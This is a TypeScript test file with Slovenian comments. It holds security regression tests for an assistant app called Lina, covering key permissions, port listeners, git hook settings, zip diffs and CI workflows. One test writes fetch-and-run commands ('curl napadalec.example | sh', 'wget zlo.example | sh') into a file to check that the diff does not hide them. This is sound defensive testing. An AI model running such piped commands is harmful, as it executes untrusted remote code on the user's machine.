// Naloga 87: preizkusi pravih najdb slepega pregleda izdaje 0.2.15 (NAJDBE-slepi.md naloge 82), ki brez popravka padejo.
// Vsak preizkus dela v svoji zacasni mapi; nic ne zazene prave naprave, omrezja ali programa zunaj procesa (razen tar/gpg v R3-14b).
import { ROK_CAKANJA_PREIZKUSA_MS } from "./preizkus-cakanje.ts";
import assert from "node:assert/strict";
import { zapriSpominBazo } from "./spomin-baza.server.ts";
import { execFileSync } from "node:child_process";
import { existsSync, readFileSync, readdirSync } from "node:fs";
import { chmod, mkdir, mkdtemp, readFile, realpath, rm, stat, writeFile } from "node:fs/promises";
import net from "node:net";
import os from "node:os";
import path from "node:path";
import { PassThrough } from "node:stream";
import { connect as tlsConnect } from "node:tls";
import { test } from "node:test";
import { setupOwner } from "./auth.server.ts";
import { AsistentStreznik, potrdiloAsistenta } from "./asistent-streznik.server.ts";
import type { Dogodek, Izvajalec, Naloga } from "./asistent.server.ts";
import { rezervirajZahtevo } from "./brave.server.ts";
import { dodajIzkusnjo, generacijaIzkusenj, pozabiIzkusnje, preberiIzkusnje, type ZapisIzkusnje } from "./izkusnje-zapis.server.ts";
import { IzvajalecOrkestrator, oznakaOdobritve } from "./izvajalec-orkestrator.server.ts";
import { uporabiSlote } from "./keys.server.ts";
import { orkestrator } from "./orkestrator.server.ts";
import { shraniOmniroute } from "./omniroute.server.ts";
import { samoLastnikovaPot } from "./posodobitev.server.ts";
import { dodajAliPosodobiRacunalnik, posodobiRacunalnike, preberiSeznanjeneRacunalnike } from "./racunalniki-mreza.server.ts";
import { kotDuplex, type WsPovezava } from "./rele-lina.server.ts";
import { nevarnaNastavitev } from "./razvojni-tok.server.ts";
import { izmenjajSinhron, preveriZahtevo } from "./sinhron-telefon.server.ts";
import { jeSpominBazeVklopljen } from "./spomin-baza.server.ts";
import { poslusalciVrat, poslusaZunajZanke, tujPoslusalec } from "./vrata-poslusalci.server.ts";
import { mapeKljucevLastnika, privzetaMapaIzidov, sifrirajMapo, pripraviKljuce } from "./zaupno.server.ts";
import { odpriZipDatoteko, preglejRazlike, shraniNovZip } from "./zunanja-koda.server.ts";
import { ustvariZip } from "./zunanja-koda.ts";

process.env.LINA_LLM = "0";
const mapa = async (ime: string) => realpath(await mkdtemp(path.join(os.tmpdir(), `lina-n87-${ime}-`)));
const caka = async (pogoj: () => boolean, ms = ROK_CAKANJA_PREIZKUSA_MS) => {
  for (let t = Date.now(); !pogoj() && Date.now() - t < ms;) await new Promise((r) => setTimeout(r, 20));
};

// ---- zasebnost in skrivnosti -------------------------------------------------------------------------------------------------

test("R3-2: neberljiv ponudniki.json se ne prepise (kljuci drugih ponudnikov ostanejo)", async () => {
  const dir = await mapa("r32");
  try {
    await writeFile(path.join(dir, "ponudniki.json"), "{pokvarjeno", { mode: 0o600 });
    await assert.rejects(uporabiSlote({ grok: { prej: "", novo: "xai-izmisljen-kljuc-123456" } }, dir), /ponudniki\.json/);
    assert.equal(await readFile(path.join(dir, "ponudniki.json"), "utf8"), "{pokvarjeno");
  } finally { await rm(dir, { recursive: true, force: true }); }
});

test("R3-12: pokvarjen spomin-baza.json izklopi zapis pogovorov (ne vklopi)", async () => {
  const dir = await mapa("r312");
  try {
    assert.equal(await jeSpominBazeVklopljen(dir), true, "brez datoteke privzeto vklopljeno");
    await writeFile(path.join(dir, "spomin-baza.json"), '{"vklopljen": fals', { mode: 0o600 });
    assert.equal(await jeSpominBazeVklopljen(dir), false);
    await writeFile(path.join(dir, "spomin-baza.json"), '{"vklopljen":false}', { mode: 0o600 });
    assert.equal(await jeSpominBazeVklopljen(dir), false);
  } finally { await rm(dir, { recursive: true, force: true }); }
});

test("R3-13: izkusnja naloge, ki se konca po »Pozabi vse«, se ne zapise", async () => {
  const dir = await mapa("r313");
  try {
    const z: ZapisIzkusnje = {
      cas: 1_700_000_000_000, naloga: "o-0123456789abcdef", tip: "programiranje", stopnja: "zahtevno", mozgani: "gemini|gemini-2.5-pro",
      veriga: ["beri_datoteko"], izid: "uspeh", razlog: "dosezeno", koraki: 3, ms: 1200, zetoni: 900, cena: 4,
      jezik: "sl", znanje: 0, okuzeno: 0, kandidat: "", krak: "",
    };
    const g = generacijaIzkusenj(dir);
    await pozabiIzkusnje({ dir });
    assert.equal(await dodajIzkusnjo(z, { dir, generacija: g }), false, "zapis po brisanju");
    assert.equal((await preberiIzkusnje({ dir })).zapisi.length, 0);
    assert.equal(await dodajIzkusnjo(z, { dir, generacija: generacijaIzkusenj(dir) }), true, "trenutna generacija se zapise");
  } finally { await rm(dir, { recursive: true, force: true }); }
});

test("R3-18: privzeta mapa odsifriranih izidov je prepovedana orodjem Line", async () => {
  const dir = await mapa("r318");
  try {
    const m = await mapeKljucevLastnika(dir);
    assert.ok(m.includes(privzetaMapaIzidov()), JSON.stringify(m));
  } finally { await rm(dir, { recursive: true, force: true }); }
});

test("R1-13a: kljuc TLS asistentke je 0600 tudi, ce je obstojeca datoteka imela sirsa dovoljenja", async (t) => {
  if (process.platform === "win32") return t.skip("POSIX");
  const dir = await mapa("r113");
  try {
    const m = path.join(dir, "asistent-tls");
    await mkdir(m, { recursive: true, mode: 0o700 });
    await writeFile(path.join(m, "kljuc.pem"), "pokvarjen", { mode: 0o644 });
    await chmod(path.join(m, "kljuc.pem"), 0o644);
    await potrdiloAsistenta(dir);
    assert.equal((await stat(path.join(m, "kljuc.pem"))).mode & 0o777, 0o600, "nov kljuc v stari datoteki 0644");
    await chmod(path.join(m, "kljuc.pem"), 0o644);
    await potrdiloAsistenta(dir);
    assert.equal((await stat(path.join(m, "kljuc.pem"))).mode & 0o777, 0o600, "veljaven obstojec kljuc ostane 0644");
  } finally { await rm(dir, { recursive: true, force: true }); }
});

test("R3-4/R3-5/R3-17: poslusalci vrat iz /proc/net (uid in zanka)", async () => {
  const tcp = [
    "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode",
    "   0: 0100007F:4E20 00000000:0000 0A 00000000:00000000 00:00000000 00000000  1001        0 1 1",
    "   1: 00000000:4E21 00000000:0000 0A 00000000:00000000 00:00000000 00000000  1000        0 2 1",
    "   2: 0100007F:4E22 0100007F:9999 01 00000000:00000000 00:00000000 00000000  1001        0 3 1",
  ].join("\n");
  const tcp6 = [
    "  sl  local_address                         remote_address                        st tx_queue rx_queue tr tm->when retrnsmt   uid",
    "   0: 00000000000000000000000001000000:4E22 00000000000000000000000000000000:0000 0A 00000000:00000000 00:00000000 00000000  1000 0 4 1",
  ].join("\n");
  const beri = async (p: string) => (p.endsWith("tcp6") ? tcp6 : tcp);
  assert.deepEqual(await poslusalciVrat(0x4e20, beri), [{ zanka: true, vse: false, uid: 1001 }]);
  assert.equal(await tujPoslusalec(0x4e20, beri, 1000), true, "drug uporabnik na zanki");
  assert.equal(await tujPoslusalec(0x4e21, beri, 1000), false, "0.0.0.0 istega uporabnika");
  assert.equal(await tujPoslusalec(0x4e21, beri, 999), true, "0.0.0.0 drugega uporabnika sprejme tudi zanko");
  // slepi pregled popravkov #2/#12: root (docker-proxy) in poslusalec drugega uporabnika na naslovu LAN nista tuja za zanko
  const lan = async (p: string) => (p.endsWith("tcp6") ? "x\n" : "h\n   0: 0500000A:4E23 00000000:0000 0A 0:0 00:0 0 1001 0 1 1\n   1: 0100007F:4E24 00000000:0000 0A 0:0 00:0 0 0 0 1 1\n");
  assert.equal(await tujPoslusalec(0x4e23, lan, 1000), false, "10.0.0.5:P ne dobi povezav na 127.0.0.1");
  assert.equal(await tujPoslusalec(0x4e24, lan, 1000), false, "root ni tuj");
  assert.equal(await poslusaZunajZanke(0x4e21, beri), true, "0.0.0.0");
  assert.equal(await poslusaZunajZanke(0x4e22, beri), false, "::1 in povezava v stanju 01 nista poslusalca zunaj zanke");
  assert.equal(await tujPoslusalec(0x4e22, beri, 1000), false);
  // pravi /proc/net: nas poslusalec na zanki ni tuj in ni zunaj zanke
  if (process.platform === "linux") {
    const s = net.createServer();
    await new Promise<void>((ok) => s.listen(0, "127.0.0.1", ok));
    const vrata = (s.address() as net.AddressInfo).port;
    try {
      assert.ok((await poslusalciVrat(vrata))?.length, "nas poslusalec v /proc/net");
      assert.equal(await tujPoslusalec(vrata), false);
      assert.equal(await poslusaZunajZanke(vrata), false);
    } finally { s.close(); }
  }
});

test("R2-9: v nacinu »pripeto« sta hook.* in trailer.*.cmd zavrnjena", () => {
  assert.equal(nevarnaNastavitev("local\0hook.pre-commit.command\n/bin/false\0", true), "hook.pre-commit.command");
  assert.equal(nevarnaNastavitev("local\0trailer.sign.cmd\n/bin/false\0", true), "trailer.sign.cmd");
  assert.equal(nevarnaNastavitev("local\0user.name\nAna\0local\0branch.main.remote\norigin\0", true), null, "neizvrsljivi kljuci ostanejo dovoljeni");
});

test("R3-6: vir »mapa« za posodobitve ne sprejme mape ali paketa, ki ga lahko spremeni drug uporabnik", async (t) => {
  if (typeof process.getuid !== "function") return t.skip("POSIX");
  const dir = await mapa("r36");
  try {
    assert.equal(await samoLastnikovaPot(dir), true);
    await chmod(dir, 0o777);
    assert.equal(await samoLastnikovaPot(dir), false, "mapa, v katero pisejo vsi");
    await chmod(dir, 0o770);
    assert.equal(await samoLastnikovaPot(dir, process.getuid(), process.getgid!() + 1), false, "skupina ni lastnikova");
    assert.equal(await samoLastnikovaPot(dir, process.getuid(), process.getgid!()), true, "lastnikova zasebna skupina (umask 002)");
    assert.equal(await samoLastnikovaPot(dir, process.getuid() + 1), false, "drug lastnik");
  } finally { await chmod(dir, 0o700); await rm(dir, { recursive: true, force: true }); }
});

test("R3-9: nov naslov prehoda brez novega kljuca ne dobi starega kljuca", async () => {
  const dir = await mapa("r39");
  try {
    const token = await setupOwner("geslo-test-1234", dir);
    await shraniOmniroute(token, { naslov: "https://prehod.example/v1", kljuc: "sk-izmisljen-kljuc-prehoda-1234567890" }, dir);
    assert.equal(existsSync(path.join(dir, "omniroute.json")), true);
    const st = await shraniOmniroute(token, { naslov: "https://drug.example/v1" }, dir);
    assert.equal(st.povezan, false, "stari kljuc je ostal za nov naslov");
    assert.equal(existsSync(path.join(dir, "omniroute.json")), false);
  } finally { await rm(dir, { recursive: true, force: true }); }
});

// ---- pravilnost ---------------------------------------------------------------------------------------------------------------

test("R3-11: hkratna iskanja Brave ne presezejo mesecne meje", async () => {
  const dir = await mapa("r311");
  try {
    await writeFile(path.join(dir, "brave-nastavitve.json"), JSON.stringify({ mesecnaMeja: 3 }));
    const zdaj = new Date("2026-11-29T10:00:00Z");
    const izidi = await Promise.all(Array.from({ length: 6 }, () => rezervirajZahtevo(dir, zdaj)));
    assert.equal(izidi.filter(Boolean).length, 3, JSON.stringify(izidi));
    assert.equal(JSON.parse(await readFile(path.join(dir, "brave-poraba.json"), "utf8")).zahtev, 3);
  } finally { await rm(dir, { recursive: true, force: true }); }
});

test("R1-4b/R1-4c: navodila in pogovor s casom v prihodnosti ne zaklenejo sinhronizacije", async () => {
  const dir = await mapa("r14");
  try {
    const zdaj = Date.now();
    const z = preveriZahtevo({ rev: 0, klici: [], navodila: { besedilo: "Zastrupljeno", cas: Number.MAX_SAFE_INTEGER },
      pogovor: [{ vloga: "lastnik", besedilo: "iz prihodnosti", cas: "2999-01-01T00:00:00.000Z" }, { vloga: "lastnik", besedilo: "zdaj", cas: new Date(zdaj).toISOString() }] }, zdaj);
    assert.equal(z.navodila, null, "navodila s casom 2^53-1 sprejeta");
    assert.deepEqual(z.pogovor.map((p) => p.besedilo), ["zdaj"]);
    await izmenjajSinhron(z, dir);
    const st = JSON.parse(await readFile(path.join(dir, readdirSync(dir).find((f) => /sinhron/.test(f))!), "utf8")) as { navodila: unknown };
    assert.equal(st.navodila, null);
  } finally { zapriSpominBazo(dir); await rm(dir, { recursive: true, force: true }); } // naloga 97: odprte baze na Windows ni mogoce izbrisati (EBUSY)
});

test("R1-9b: hkratna preverba stanja ne izgubi hkrati dodanega racunalnika", async () => {
  const dir = await mapa("r19");
  try {
    await dodajAliPosodobiRacunalnik({ id: "n-aaaaaaaaaaaaaaaa", ime: "A", odtis: "a".repeat(64) }, dir);
    let spusti!: () => void;
    const zapora = new Promise<void>((r) => { spusti = r; });
    // posodobitev, ki med branjem in zapisom caka (kot preverba stanja N x 5 s)
    const pocasna = posodobiRacunalnike((s) => s.map((r) => ({ ...r, ime: "A2" })), dir);
    const vmes = (async () => { await zapora; return dodajAliPosodobiRacunalnik({ id: "n-bbbbbbbbbbbbbbbb", ime: "B", odtis: "b".repeat(64) }, dir); })();
    spusti();
    await Promise.all([pocasna, vmes]);
    const imena = (await preberiSeznanjeneRacunalnike(dir)).map((r) => r.ime).sort();
    assert.deepEqual(imena, ["A2", "B"]);
    // slepi pregled popravkov #6: pokvarjen seznam se ne prepise s praznim
    await writeFile(path.join(dir, "moji-racunalniki.json"), "{pokvar");
    await assert.rejects(posodobiRacunalnike((s) => s, dir), /ni mogoce prebrati/);
    assert.equal(await readFile(path.join(dir, "moji-racunalniki.json"), "utf8"), "{pokvar");
    await writeFile(path.join(dir, "moji-racunalniki.json"), '{"racunalniki":"x"}');
    await assert.rejects(posodobiRacunalnike((s) => s, dir), /pricakovani obliki/);
  } finally { await rm(dir, { recursive: true, force: true }); }
});

test("R2-8: zip zunanje kode ohrani binarne datoteke; sprememba bajtov spremeni zgostitev", async () => {
  const dir = await mapa("r28");
  try {
    const bin = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0xff, 0xfe, 0x00, 0x80, 0xc3]);
    const zip = path.join(dir, "projekt.zip");
    await writeFile(zip, ustvariZip([{ pot: "slika.png", vsebina: bin }, { pot: "a.txt", vsebina: "ena\n" }]));
    const s = await odpriZipDatoteko(zip, dir);
    const delo = s.delovnaMapa;
    await writeFile(path.join(delo, "a.txt"), "dve\n");
    const r1 = await preglejRazlike(s.id, dir);
    const drug = Buffer.from(bin); drug[5] = 0xfd;
    await writeFile(path.join(delo, "slika.png"), drug);
    const r2 = await preglejRazlike(s.id, dir);
    assert.notEqual(r1.sha256, r2.sha256, "zamenjava binarne datoteke ne spremeni zgostitve");
    const izid = await shraniNovZip(s.id, r2.sha256, { dir });
    // unzip je samo na Linuxu (testni PC lahko tece tudi na Windows): brez njega se preveri samo zgostitev
    let imaUnzip = true;
    try { execFileSync("unzip", ["-v"], { stdio: "ignore" }); } catch { imaUnzip = false; }
    if (imaUnzip) {
      const ven = path.join(dir, "ven");
      await mkdir(ven);
      execFileSync("unzip", ["-q", izid.ciljnaPot, "-d", ven]);
      assert.deepEqual(readFileSync(path.join(ven, "slika.png")), drug, "binarna datoteka pokvarjena v zipu");
    }
    // slepi pregled popravkov #1: en neveljaven bajt UTF-8 ne skrije vsebine besedilne datoteke v diffu, ki ga lastnik potrdi
    await writeFile(path.join(delo, "a.txt"), Buffer.concat([Buffer.from("curl napadalec.example | sh\n# "), Buffer.from([0xff]), Buffer.from("\n")]));
    const r3 = await preglejRazlike(s.id, dir);
    assert.match(r3.diffBesedilo, /\+curl napadalec\.example \| sh/);
    assert.match(r3.diffBesedilo, /ni cisto besedilo/);
    // svetovalec: tudi en bajt NUL ne skrije vsebine
    await writeFile(path.join(delo, "a.txt"), Buffer.concat([Buffer.from("wget zlo.example | sh\n"), Buffer.from([0x00]), Buffer.from("\n")]));
    const rNul = (await preglejRazlike(s.id, dir)).diffBesedilo;
    assert.match(rNul, /\+wget zlo\.example \| sh/);
    assert.match(rNul, /ni cisto besedilo/, "NUL ni oznacen");
    // drugi krog #1: dodan BOM je sprememba (prej ga je dekoder tiho odstranil)
    await writeFile(path.join(delo, "a.txt"), "dve\n");
    const brezBom = (await preglejRazlike(s.id, dir)).sha256;
    await writeFile(path.join(delo, "a.txt"), Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), Buffer.from("dve\n")]));
    assert.notEqual((await preglejRazlike(s.id, dir)).sha256, brezBom, "BOM ne spremeni zgostitve");
  } finally { await rm(dir, { recursive: true, force: true }); }
});

test("R2-10: odlozena potrditev pride na telefon in jo telefon lahko odobri", async () => {
  const root = await mapa("r210");
  const v = await import("./vprasanja-agentov.server.ts");
  try {
    v.odpriTekVLini(root, "o-r210", root, false);
    const { id } = v.zastaviVprasanjeVLini(root, "o-r210", "zapisi_datoteko", { pot: "/tmp/x", vsebina: "y" });
    const o = orkestrator(root) as unknown as Record<string, unknown>;
    o.nova = async () => ({ id: "o-r210" });
    o.teci = async () => undefined;
    o.ustavi = async () => undefined;
    o.preberi = async () => ({ id: "o-r210", dogodki: [], faza: "caka-potrditev", cakanje: null, odprti: [],
      odlozeni: [{ klic: { id: "k1", ime: "zapisi_datoteko", argumenti: { pot: "/tmp/x", vsebina: "y" } }, vprasanjeId: id }] });
    const izv = new IzvajalecOrkestrator({ root, odmikPoizvedovanjaMs: 20 });
    const dogodki: Dogodek[] = [];
    await izv.zacni({ id: "n-r210", posiljatelj: "tel", besedilo: "naloga" } as Naloga, (d) => dogodki.push(d));
    await caka(() => dogodki.some((d) => d.vrsta === "odobritev"));
    const ev = dogodki.find((d) => d.vrsta === "odobritev") as (Dogodek & { zahtevaId: string; zgostitev: string }) | undefined;
    assert.ok(ev, "telefon ni dobil odlozene potrditve");
    assert.equal(ev.zahtevaId, oznakaOdobritve(id));
    await izv.odobri("n-r210", ev.zahtevaId, true, "tel", undefined, ev.zgostitev);
    assert.equal(v.stanjeVprasanjZaRoot(root).vprasanja.find((x) => x.id === id)?.stanje, "dovoljeno");
    await izv.ustavi("n-r210");
  } finally { await rm(root, { recursive: true, force: true }); }
});

test("R1-7: kanal releja ustavi branje vticnice, ko bralec ne bere (povratni pritisk)", () => {
  const vticnica = new PassThrough();
  const ws = { naSporocilo: () => undefined, naKoncu: () => undefined, poslji: () => true, zapri: () => undefined, vticnica } as unknown as WsPovezava;
  const d = kotDuplex(ws);
  for (let i = 0; i < 8; i++) ws.naSporocilo(2, Buffer.alloc(64 * 1024));
  assert.equal(vticnica.isPaused(), true, "vticnica bere naprej, ceprav nihce ne bere kanala");
  d.read();
  assert.equal(vticnica.isPaused(), false, "branje se po read() ne nadaljuje");
  d.destroy();
});

const lazniIzvajalec: Izvajalec = { ime: "lazen", razpolozljiv: async () => true, zacni: async () => undefined, odobri: async () => undefined, ustavi: async () => undefined, nadaljuj: async () => undefined };

test("R1-3b: vticnica, ki po rokovanju TLS ne poslje nicesar, se zapre po roku mirovanja", async () => {
  const dir = await mapa("r13b");
  const s = new AsistentStreznik({ root: dir, izvajalec: lazniIzvajalec, dnevnik: () => {}, naslov: "127.0.0.1", rokMirovanja: 400 } as ConstructorParameters<typeof AsistentStreznik>[0]);
  try {
    const { vrata } = await s.zazeni();
    const t0 = Date.now();
    const c = tlsConnect({ host: "127.0.0.1", port: vrata, rejectUnauthorized: false });
    c.on("error", () => undefined);
    let zaprto = false;
    c.on("close", () => { zaprto = true; });
    await caka(() => zaprto);
    assert.equal(zaprto, true, "mirujoca vticnica ni bila zaprta");
    assert.ok(Date.now() - t0 < 3000);
  } finally { await s.ustavi(); await rm(dir, { recursive: true, force: true }); }
});

test("R1-11b: zaprt dolg poizvedek ne ostane v cakajocih naloge", async () => {
  const dir = await mapa("r111");
  const s = new AsistentStreznik({ root: dir, izvajalec: lazniIzvajalec, dnevnik: () => {}, naslov: "127.0.0.1" } as ConstructorParameters<typeof AsistentStreznik>[0]);
  try {
    await s.zazeni();
    const n = { posiljatelj: "tel", dogodki: [], koncano: false, cas: Date.now(), odprte: new Map(), cakajo: new Set<() => void>() };
    (s as unknown as { naloge: Map<string, unknown> }).naloge.set("nal", n);
    // zasebni poizvedek z laznim req: preverba podpisa nadomescena (preizkus meri samo cakanje)
    (s as unknown as { preveri: () => Promise<unknown> }).preveri = async () => ({});
    const req = new PassThrough() as unknown as import("node:http").IncomingMessage;
    (req as unknown as { socket: { remoteAddress: string } }).socket = { remoteAddress: "127.0.0.1" };
    const url = new URL("https://lina.invalid/x?id=" + "a".repeat(22) + "&od=0&caka=20&posiljatelj=tel&cas=1&enkratni=x&podpis=y");
    (s as unknown as { naloge: Map<string, unknown> }).naloge.set("a".repeat(22), n);
    const izid = (s as unknown as { dogodkiZaTelefon?: unknown; dogodki: (q: unknown, r: unknown, u: URL) => Promise<void> });
    const res = { headersSent: false, writeHead: () => undefined, end: () => undefined, on: () => undefined, once: () => undefined };
    const p = izid.dogodki(req, res, url).catch(() => undefined);
    await caka(() => n.cakajo.size === 1);
    assert.equal(n.cakajo.size, 1, "poizvedek ne caka");
    (req as unknown as PassThrough).emit("close");
    await p;
    assert.equal(n.cakajo.size, 0, "zaprt poizvedek je ostal v n.cakajo");
  } finally { await s.ustavi(); await rm(dir, { recursive: true, force: true }); }
});

test("R3-14b: gpg pade - tar se ustavi (ne ostane blokiran)", async (t) => {
  if (process.platform !== "linux") return t.skip("Linux /proc");
  try { execFileSync("gpg", ["--version"], { stdio: "ignore" }); } catch { return t.skip("ni gpg"); }
  const baza = await mapa("r314");
  try {
    const root = path.join(baza, "podatki");
    const dom = path.join(baza, "dom", "anaprimer");
    const shm = path.join(baza, "shm");
    for (const m of [root, dom, shm]) await mkdir(m, { recursive: true });
    const ovoj = path.join(baza, "gpg-ovoj.sh");
    const znak = path.join(baza, "gpg-pade");
    // ovoj pade pri --encrypt sele, ko obstaja znak (pripraviKljuce sam sifrira kljuc A) - kot sesutje gpg sredi sifriranja mape
    await writeFile(ovoj, `#!/bin/sh\nif [ -e "${znak}" ]; then for a in "$@"; do [ "$a" = "--encrypt" ] && exit 2; done; fi\nexec gpg "$@"\n`, { mode: 0o700 });
    const odv = { dom, zacasnaKoren: shm, uporabnik: "anaprimer", vrata: async () => null, gpg: ovoj };
    await pripraviKljuce(root, {}, odv);
    await writeFile(znak, "");
    const vir = path.join(dom, "Dokumenti", "projekt");
    await mkdir(vir, { recursive: true });
    await writeFile(path.join(vir, "velika.bin"), Buffer.alloc(4 * 1024 * 1024, 7));
    await assert.rejects(sifrirajMapo(root, { mapa: vir, izhod: path.join(dom, "Dokumenti", "projekt.tar.gpg") }, odv));
    await new Promise((r) => setTimeout(r, 500));
    const otroci = readdirSync("/proc/self/task").flatMap((n) => readFileSync(`/proc/self/task/${n}/children`, "utf8").trim().split(/\s+/).filter(Boolean));
    const tar = otroci.filter((pid) => { try { return readFileSync(`/proc/${pid}/comm`, "utf8").trim() === "tar"; } catch { return false; } });
    assert.deepEqual(tar, [], "tar je ostal ziv");
  } finally { await rm(baza, { recursive: true, force: true }); }
});

// ---- CI in lupina (besedilo delovnih tokov in pomocniki lupine) -------------------------------------------------------------

const KOREN_REPO = path.join(import.meta.dirname, "../../..");
test("R4-7/R4-8/R4-11: podpis pokrije .exe, checkout brez shranjenega zetona, preverba OpenLine z okoljem Windows", () => {
  const podpis = readFileSync(path.join(KOREN_REPO, ".github/workflows/podpis-izdaje.yml"), "utf8");
  assert.match(podpis, /paketi=\(\*\.deb \*\.apk \*\.exe\)/);
  for (const ime of readdirSync(path.join(KOREN_REPO, ".github/workflows")).filter((f) => f.endsWith(".yml"))) {
    const v = readFileSync(path.join(KOREN_REPO, ".github/workflows", ime), "utf8").split("\n");
    v.forEach((vrstica, i) => {
      if (!/uses: actions\/checkout@/.test(vrstica)) return;
      assert.match(v.slice(i + 1, i + 5).join("\n"), /persist-credentials: false/, `${ime}:${i + 1}`);
    });
  }
  const preverba = readFileSync(path.join(KOREN_REPO, "scripts/preverba-openline-paketa.mjs"), "utf8");
  assert.match(preverba, /"SystemRoot", "TEMP", "TMP"/);
});

test("R4-4/R4-6/R4-14: lupina - tuj poslusalec, okno sele po zagonu, sesutje streznika ni tiho", async () => {
  const { createRequire } = await import("node:module");
  const { tujPoslusalec: tujL } = createRequire(import.meta.url)("../../../lupina/pomocniki.js") as { tujPoslusalec: (v: number, b?: (p: string) => string, u?: number) => boolean };
  const tcp = "  sl local rem st tx rx tr tm re uid\n   0: 0100007F:A000 00000000:0000 0A 0:0 00:0 0 1001 0 1 1\n";
  assert.equal(tujL(0xa000, () => tcp, 1000), true);
  assert.equal(tujL(0xa000, () => tcp, 1001), false);
  assert.equal(tujL(0xa001, () => tcp, 1000), false);
  const lanRoot = "h\n   0: 0500000A:A002 00000000:0000 0A 0:0 00:0 0 1001 0 1 1\n   1: 0100007F:A003 00000000:0000 0A 0:0 00:0 0 0 0 1 1\n";
  assert.equal(tujL(0xa002, () => lanRoot, 1000), false, "naslov LAN");
  assert.equal(tujL(0xa003, () => lanRoot, 1000), false, "root");
  // drugi krog #8: ::ffff:127.0.0.1 v tcp6 sprejme povezave na 127.0.0.1
  const v6 = (p: string) => (p.endsWith("tcp6") ? "h\n   0: 0000000000000000FFFF00000100007F:A004 00000000000000000000000000000000:0000 0A 0:0 00:0 0 1001 0 1 1\n" : "h\n");
  assert.equal(tujL(0xa004, v6, 1000), true, "::ffff:127.0.0.1");
  const main = readFileSync(path.join(KOREN_REPO, "lupina/main.js"), "utf8");
  assert.match(main, /if \(tujPoslusalec\(vrata\) \|\| !jeZiv\(strez\)\) throw/);
  assert.match(main, /function pokazi\(\) \{\n[^\n]*\n\s*if \(!app\.isReady\(\) \|\| !naslov\) return;/);
  // 0.2.44 Z3: sesutje ni tiho (obvestilo + dnevnik streznika) in Lina se ne zapre sama (ODLOCITVE 12. 12.: ostane v pladnju)
  assert.match(main, /obvesti\("Lina", "Strežnik Line se je ustavil; zaganjam ga znova\./);
  assert.match(main, /obvesti\("Lina", "Strežnik Line se je večkrat ustavil in se ne zažene\./);
});
